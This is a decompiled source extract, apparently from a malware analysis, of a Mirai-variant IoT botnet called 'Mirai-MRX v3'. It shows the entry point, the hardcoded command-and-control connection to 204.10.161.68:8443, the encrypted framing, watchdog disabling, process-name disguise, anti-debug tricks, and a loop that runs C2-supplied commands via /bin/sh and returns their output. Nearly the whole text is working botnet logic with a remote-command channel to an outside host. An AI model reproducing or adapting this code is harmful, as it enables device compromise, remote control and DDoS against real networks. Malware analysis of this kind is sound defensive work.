/*
 * Mirai-MRX v3 — Entry point, C2 connection (204.10.161[.]68:8443), frame I/O & anti-debug
 * Auto-extracted clean module from Ghidra decompilation (no libc/glibc noise)
 */

// ---------------------------------------------------------
// Function: main @ 00010418
// ---------------------------------------------------------

/* WARNING: Restarted to delay deadcode elimination for space: ram */

undefined4 main(int param_1,int *param_2)

{
  undefined1 uVar1;
  ushort uVar2;
  int iVar3;
  undefined4 uVar4;
  uint uVar5;
  void *pvVar6;
  __pid_t _Var7;
  ushort *__ptr;
  uint uVar8;
  __pid_t __pid;
  time_t tVar9;
  ssize_t sVar10;
  __pid_t _Var11;
  time_t tVar12;
  int extraout_r1;
  uint extraout_r1_00;
  char cVar13;
  int iVar14;
  size_t sVar15;
  int iVar16;
  undefined1 *puVar17;
  size_t local_61c;
  int local_618 [2];
  timeval local_610;
  sockaddr local_604;
  sigset_t sStack_5f4;
  fd_set fStack_574;
  fd_set fStack_4f4;
  int local_474;
  ushort local_470;
  undefined1 auStack_46c [32];
  undefined1 local_44c [32];
  undefined4 local_42c;
  undefined4 uStack_428;
  undefined4 uStack_424;
  undefined4 uStack_420;
  undefined2 local_41c;
  int local_2c;
  
  local_2c = *DAT_00010f88;
  unlink((char *)*param_2);
  sigemptyset(&sStack_5f4);
  sigaddset(&sStack_5f4,2);
  sigprocmask(0,&sStack_5f4,(sigset_t *)0x0);
  signal(0x11,(__sighandler_t)0x1);
  signal(5,anti_gdb_entry);
  signal(0xf,(__sighandler_t)0x1);
  signal(1,(__sighandler_t)0x1);
  signal(3,(__sighandler_t)0x1);
  signal(0xd,(__sighandler_t)0x1);
  iVar3 = open("/dev/watchdog",2);
  if ((iVar3 != -1) || (iVar3 = open("/dev/misc/watchdog",2), iVar3 != -1)) {
    local_610.tv_sec = 1;
    ioctl(iVar3,0x80045704,&local_610);
    close(iVar3);
  }
  chdir("/");
  LOCAL_ADDR = util_local_addr();
  srv_addr._0_2_ = 2;
  srv_addr._4_4_ = inet_addr("204.10.161.68");
  srv_addr._2_2_ = 0xfb20;
  iVar14 = *param_2;
  local_42c = DAT_0007d10c;
  uStack_428 = DAT_0007d110;
  uStack_424 = DAT_0007d114;
  uStack_420 = DAT_0007d118;
  local_41c = (short)DAT_0007d11c;
  fStack_4f4.fds_bits[0] = DAT_0007d120;
  fStack_4f4.fds_bits[1] = DAT_0007d124;
  fStack_4f4.fds_bits[2] = DAT_0007d128;
  fStack_4f4.fds_bits[3] = DAT_0007d12c;
  fStack_4f4.fds_bits[4] = DAT_0007d130;
  fStack_4f4.fds_bits[5] = DAT_0007d134;
  fStack_4f4.fds_bits[6] = DAT_0007d138;
  fStack_4f4.fds_bits[7] = DAT_0007d13c;
  fStack_4f4.fds_bits[8] = DAT_0007d140;
  iVar16 = 0;
  iVar3 = 0;
  cVar13 = -0x51;
  puVar17 = local_44c;
  do {
    iVar16 = iVar16 + 2;
    uVar1 = *(undefined1 *)((int)&local_42c + iVar3 + 1);
    puVar17[1] = *(undefined1 *)((int)&local_42c + iVar3);
    *puVar17 = uVar1;
    uVar4 = util_strlen(iVar14);
    __aeabi_idivmod(iVar16,uVar4);
    iVar3 = ((iVar3 + 7) * 2 >> 1) + -4;
    cVar13 = cVar13 + ~*(byte *)(iVar14 + extraout_r1);
    puVar17 = puVar17 + 2;
  } while (iVar16 != 0xc);
  __aeabi_uidivmod(cVar13,9);
  (*(code *)fStack_4f4.fds_bits[extraout_r1_00 & 0xff])();
  iVar3 = util_strcmp(iVar14,local_44c);
  util_zero(&local_42c,0x12);
  util_zero(local_44c,0xc);
  if (iVar3 != 0) {
    raise(5);
  }
  ensure_single_instance();
  rand_init();
  util_zero(local_44c,0x20);
  if ((param_1 == 2) && (iVar3 = util_strlen(param_2[1]), iVar3 < 0x20)) {
    util_strcpy(local_44c,param_2[1]);
    iVar3 = param_2[1];
    uVar4 = util_strlen(iVar3);
    util_zero(iVar3,uVar4);
  }
  uVar5 = rand_next();
  uVar4 = *(undefined4 *)(fake_names + (uVar5 % 0xc) * 4);
  iVar3 = util_strlen(uVar4);
  iVar14 = util_strlen(*param_2);
  if (iVar3 < iVar14) {
    util_strcpy(*param_2,uVar4);
  }
  uVar5 = rand_next();
  util_strcpy(auStack_46c,*(undefined4 *)(fake_names + (uVar5 % 0xc) * 4));
  prctl(0xf,auStack_46c);
  table_unlock_val(2);
  pvVar6 = (void *)table_retrieve_val(2,&local_61c);
  write(1,pvVar6,local_61c);
  write(1,"\n",1);
  table_lock_val(2);
  _Var7 = fork();
  if (0 < _Var7) {
    if (local_2c == *DAT_00010f88) {
      return 0;
    }
                    /* WARNING: Subroutine does not return */
    __stack_chk_fail();
  }
  _Var7 = setsid();
  close(0);
  close(1);
  close(2);
  attack_init();
  killer_init();
  scanner_init();
  iVar3 = 0;
LAB_0001080c:
  do {
    while( true ) {
      do {
        uVar5 = fd_ctrl;
        memset(&fStack_574,0,0x80);
        memset(&fStack_4f4,0,0x80);
        if (uVar5 != 0xffffffff) {
          iVar14 = __fdelt_chk(uVar5);
          fStack_574.fds_bits[iVar14] = fStack_574.fds_bits[iVar14] | 1 << (fd_ctrl & 0x1f);
        }
        if ((fd_serv == 0xffffffff) && (uVar5 = socket(2,1,0), fd_serv = uVar5, uVar5 != 0xffffffff)
           ) {
          uVar8 = fcntl(uVar5,3,0);
          fcntl(uVar5,4,uVar8 | 0x800);
          if (resolve_func != (code *)0x0) {
            (*resolve_func)();
          }
          pending_connection = '\x01';
          connect(fd_serv,(sockaddr *)srv_addr,0x10);
        }
        if (pending_connection == '\0') {
          iVar14 = __fdelt_chk(fd_serv);
          fStack_574.fds_bits[iVar14] = fStack_574.fds_bits[iVar14] | 1 << (fd_serv & 0x1f);
        }
        else {
          iVar14 = __fdelt_chk(fd_serv);
          fStack_4f4.fds_bits[iVar14] = fStack_4f4.fds_bits[iVar14] | 1 << (fd_serv & 0x1f);
        }
        local_610.tv_sec = 10;
        local_610.tv_usec = 0;
        uVar5 = fd_ctrl;
        if ((int)fd_ctrl <= (int)fd_serv) {
          uVar5 = fd_serv;
        }
        iVar14 = select(uVar5 + 1,&fStack_574,&fStack_4f4,(fd_set *)0x0,&local_610);
      } while (iVar14 == -1);
      iVar16 = iVar3;
      if (((iVar14 == 0) &&
          (iVar16 = iVar3 + 1, ((uint)(iVar3 * -0x55555555) >> 1 | iVar3 * -0x80000000) < 0x2aaaaaab
          )) && (crypto_ready != '\0')) {
        send_frame(0,0);
      }
      if ((fd_ctrl != 0xffffffff) &&
         (iVar3 = __fdelt_chk(fd_ctrl), (fStack_574.fds_bits[iVar3] & 1 << (fd_ctrl & 0x1f)) != 0))
      {
        local_618[1] = 0x10;
        accept(fd_ctrl,&local_604,(socklen_t *)(local_618 + 1));
        scanner_kill();
        killer_kill();
        attack_kill_all();
        kill(-_Var7,9);
                    /* WARNING: Subroutine does not return */
        exit(0);
      }
      iVar3 = iVar16;
      if (pending_connection == '\0') break;
      pending_connection = '\0';
      iVar14 = __fdelt_chk();
      if ((fStack_4f4.fds_bits[iVar14] & 1 << (fd_serv & 0x1f)) == 0) {
        if (fd_serv != 0xffffffff) {
          close(fd_serv);
        }
        crypto_ready = '\0';
        fd_serv = 0xffffffff;
        sleep(1);
      }
      else {
        local_618[0] = 0;
        local_618[1] = 4;
        getsockopt(fd_serv,1,4,local_618,(socklen_t *)(local_618 + 1));
        iVar14 = local_618[0];
        if (local_618[0] == 0) {
          uVar4 = rand_next();
          LOCAL_ADDR = util_local_addr();
          mrx_build_handshake(&local_42c,uVar4);
          sVar10 = send(fd_serv,&local_42c,0x12,0x4000);
          if (sVar10 != 0x12) goto LAB_00010c54;
          mrx_rng_init(DAT_00010f8c,uVar4,1);
          mrx_rng_init(DAT_00010f90,uVar4,2);
          crypto_ready = '\x01';
          tx_seq = iVar14;
          rx_last = -1;
          uVar2 = util_strlen(local_44c);
          uVar5 = (uint)uVar2;
          __ptr = (ushort *)malloc(uVar5 + 2);
          if (__ptr != (ushort *)0x0) {
            *__ptr = uVar2;
            if (uVar5 != 0) {
              util_memcpy(__ptr + 1,local_44c,uVar5);
            }
            send_frame(__ptr,uVar5 + 2);
            free(__ptr);
          }
        }
        else {
          close(fd_serv);
          fd_serv = 0xffffffff;
          uVar5 = rand_next();
          sleep(uVar5 % 10 + 1);
        }
      }
    }
  } while ((fd_serv == 0xffffffff) ||
          (iVar14 = __fdelt_chk(), (fStack_574.fds_bits[iVar14] & 1 << (fd_serv & 0x1f)) == 0));
  iVar14 = read_full(fd_serv,&local_474,6);
  uVar5 = iVar14 - 6;
  if (uVar5 != 0) {
    uVar5 = 1;
  }
  if (crypto_ready == '\0') {
    uVar5 = uVar5 | 1;
  }
  if (uVar5 == 0) {
    mrx_crypt(DAT_00010f90,&local_474,6);
    uVar5 = (uint)local_470;
    if ((uVar5 < 0x401) && ((rx_last == -1 || (rx_last + 1 == local_474)))) {
      rx_last = local_474;
      if (uVar5 == 0) goto LAB_0001080c;
      uVar8 = read_full(fd_serv,&local_42c,uVar5);
      if (uVar5 == uVar8) {
        mrx_crypt(DAT_00010f90,&local_42c,uVar5);
        if (6 < uVar5) {
          if (uStack_428._2_1_ == -1) {
            sVar15 = uVar5 - 7;
            if (0 < (int)sVar15) {
              if (0x36e < (int)sVar15) {
                sVar15 = 0x36f;
              }
              memcpy(DAT_00010f94,(void *)((int)&uStack_428 + 3),sVar15);
              cmdbuf_2[sVar15] = 0;
              iVar14 = pipe((int *)&local_604);
              if (-1 < iVar14) {
                __pid = fork();
                if (__pid < 0) {
                  close(local_604._0_4_);
                  close(local_604.sa_data._2_4_);
                }
                else {
                  if (__pid == 0) {
                    close(local_604._0_4_);
                    dup2(local_604.sa_data._2_4_,1);
                    dup2(local_604.sa_data._2_4_,2);
                    close(local_604.sa_data._2_4_);
                    iVar3 = open("/dev/null",2);
                    if ((-1 < iVar3) && (dup2(iVar3,0), 2 < iVar3)) {
                      close(iVar3);
                    }
                    if (2 < (int)fd_serv) {
                      close(fd_serv);
                    }
                    if (2 < (int)fd_ctrl) {
                      close(fd_ctrl);
                    }
                    execl("/bin/sh","sh",&DAT_0007d03c,DAT_00010f94,0);
                    execl("/system/bin/sh","sh",&DAT_0007d03c,DAT_00010f94,0);
                    /* WARNING: Subroutine does not return */
                    _exit(1);
                  }
                  iVar14 = 0;
                  close(local_604.sa_data._2_4_);
                  fcntl(local_604._0_4_,4,0x800);
                  tVar9 = time((time_t *)0x0);
                  sVar15 = 0x7ff;
LAB_00010db4:
                  while( true ) {
                    pvVar6 = (void *)(DAT_00010f98 + iVar14);
                    sVar10 = read(local_604._0_4_,pvVar6,sVar15);
                    if (sVar10 < 1) break;
                    iVar14 = iVar14 + sVar10;
                    if (0x7fe < iVar14) {
LAB_00010de8:
                      close(local_604._0_4_);
                      goto LAB_00010df0;
                    }
                    sVar15 = 0x7ff - iVar14;
                  }
                  _Var11 = waitpid(__pid,local_618 + 1,1);
                  if (__pid != _Var11) {
                    tVar12 = time((time_t *)0x0);
                    if (4 < tVar12 - tVar9) goto LAB_00010f20;
                    usleep(20000);
                    goto LAB_00010db4;
                  }
                  sVar10 = read(local_604._0_4_,pvVar6,sVar15);
                  if (0 < sVar10) {
                    iVar14 = iVar14 + sVar10;
                    goto LAB_00010de8;
                  }
LAB_00010f20:
                  close(local_604._0_4_);
                  if (iVar14 != 0) {
LAB_00010df0:
                    iVar16 = DAT_00010f98;
                    if (crypto_ready != '\0') {
                      outbuf_0[iVar14] = 0;
                      send_frame(iVar16,iVar14);
                    }
                  }
                }
              }
            }
            goto LAB_0001080c;
          }
          if (uStack_428._2_1_ == -2) {
                    /* WARNING: Subroutine does not return */
            _exit(0);
          }
        }
        attack_parse((int)&local_42c + 2,uVar5 - 2);
        goto LAB_0001080c;
      }
    }
  }
LAB_00010c54:
  teardown_connection();
  goto LAB_0001080c;
}

// ---------------------------------------------------------
// Function: resolve_cnc_addr @ 000110f8
// ---------------------------------------------------------

void resolve_cnc_addr(void)

{
  srv_addr._4_4_ = inet_addr("204.10.161.68");
  srv_addr._2_2_ = 0xfb20;
  return;
}

// ---------------------------------------------------------
// Function: teardown_connection @ 00011124
// ---------------------------------------------------------

void teardown_connection(void)

{
  if (fd_serv != -1) {
    close(fd_serv);
  }
  fd_serv = 0xffffffff;
  crypto_ready = 0;
  sleep(1);
  return;
}

// ---------------------------------------------------------
// Function: send_frame @ 00011164
// ---------------------------------------------------------

void send_frame(undefined4 param_1,int param_2)

{
  void *__buf;
  size_t __size;
  int local_24;
  undefined2 local_20;
  int local_1c;
  
  __size = param_2 + 6;
  local_20 = (undefined2)param_2;
  local_1c = *DAT_00011244;
  local_24 = tx_seq;
  __buf = malloc(__size);
  if (__buf != (void *)0x0) {
    util_memcpy(__buf,&local_24,6);
    if (0 < param_2) {
      util_memcpy((int)__buf + 6,param_1,param_2);
    }
    if (crypto_ready != '\0') {
      mrx_crypt(DAT_00011248,__buf,__size);
    }
    send(fd_serv,__buf,__size,0x4000);
    free(__buf);
    tx_seq = tx_seq + 1;
  }
  if (local_1c == *DAT_00011244) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}

// ---------------------------------------------------------
// Function: read_full @ 000113dc
// ---------------------------------------------------------

int read_full(int param_1,int param_2,int param_3)

{
  ssize_t sVar1;
  int *piVar2;
  int iVar3;
  
  iVar3 = 0;
  do {
    while( true ) {
      sVar1 = recv(param_1,(void *)(param_2 + iVar3),param_3 - iVar3,0x4000);
      if (sVar1 < 1) break;
      iVar3 = iVar3 + sVar1;
LAB_000113fc:
      if (param_3 <= iVar3) {
        return iVar3;
      }
    }
    if (sVar1 == 0) {
      return 0;
    }
    piVar2 = __errno_location();
    if (*piVar2 != 0xb) {
      if (*piVar2 != 4) {
        return -1;
      }
      goto LAB_000113fc;
    }
    usleep(2000);
    if (param_3 <= iVar3) {
      return iVar3;
    }
  } while( true );
}

// ---------------------------------------------------------
// Function: ensure_single_instance @ 0001124c
// ---------------------------------------------------------

void ensure_single_instance(void)

{
  char cVar1;
  undefined4 uVar2;
  undefined4 uVar3;
  uint uVar4;
  int *piVar5;
  int iVar6;
  undefined4 local_30;
  sockaddr local_2c;
  int local_1c;
  
  local_30 = 1;
  local_1c = *DAT_000113d8;
  fd_ctrl = socket(2,1,0);
  if (fd_ctrl == -1) goto LAB_0001136c;
  setsockopt(fd_ctrl,1,2,&local_30,4);
  iVar6 = fd_ctrl;
  uVar4 = fcntl(fd_ctrl,3,0);
  fcntl(iVar6,4,uVar4 | 0x800);
  cVar1 = local_bind_1;
  local_2c.sa_family = 2;
  piVar5 = __errno_location();
  uVar2 = LOCAL_ADDR;
  if (cVar1 == '\0') {
    local_2c.sa_data._0_2_ = 0x1994;
    *piVar5 = 0;
    uVar3 = LOCAL_ADDR;
    LOCAL_ADDR._0_1_ = (char)uVar2;
    LOCAL_ADDR._1_1_ = SUB41(uVar2,1);
    LOCAL_ADDR._2_1_ = SUB41(uVar2,2);
    LOCAL_ADDR._3_1_ = SUB41(uVar2,3);
    local_2c.sa_data[2] = (char)LOCAL_ADDR;
    local_2c.sa_data[3] = LOCAL_ADDR._1_1_;
    local_2c.sa_data[4] = LOCAL_ADDR._2_1_;
    local_2c.sa_data[5] = LOCAL_ADDR._3_1_;
    LOCAL_ADDR = uVar3;
    iVar6 = bind(fd_ctrl,&local_2c,0x10);
    if (iVar6 != -1) goto LAB_000113c4;
  }
  else {
    *piVar5 = 0;
    local_2c.sa_data[2] = '\x7f';
    local_2c.sa_data[3] = '\0';
    local_2c.sa_data[4] = '\0';
    local_2c.sa_data[5] = '\x01';
    local_2c.sa_data._0_2_ = 0x1994;
    iVar6 = bind(fd_ctrl,&local_2c,0x10);
    if (iVar6 != -1) {
LAB_000113c4:
      listen(fd_ctrl,1);
      goto LAB_0001136c;
    }
    if (*piVar5 == 99) {
      local_bind_1 = '\0';
    }
  }
  local_2c.sa_data[2] = '\0';
  local_2c.sa_data[3] = '\0';
  local_2c.sa_data[4] = '\0';
  local_2c.sa_data[5] = '\0';
  local_2c.sa_family = 2;
  local_2c.sa_data[0] = -0x6c;
  local_2c.sa_data[1] = '\x19';
  connect(fd_ctrl,&local_2c,0x10);
  sleep(5);
  close(fd_ctrl);
  killer_kill_by_port(0x1994);
  ensure_single_instance();
LAB_0001136c:
  if (local_1c == *DAT_000113d8) {
    return;
  }
                    /* WARNING: Subroutine does not return */
  __stack_chk_fail();
}

// ---------------------------------------------------------
// Function: anti_gdb_entry @ 000110e0
// ---------------------------------------------------------

void anti_gdb_entry(void)

{
  resolve_func = resolve_cnc_addr;
  return;
}

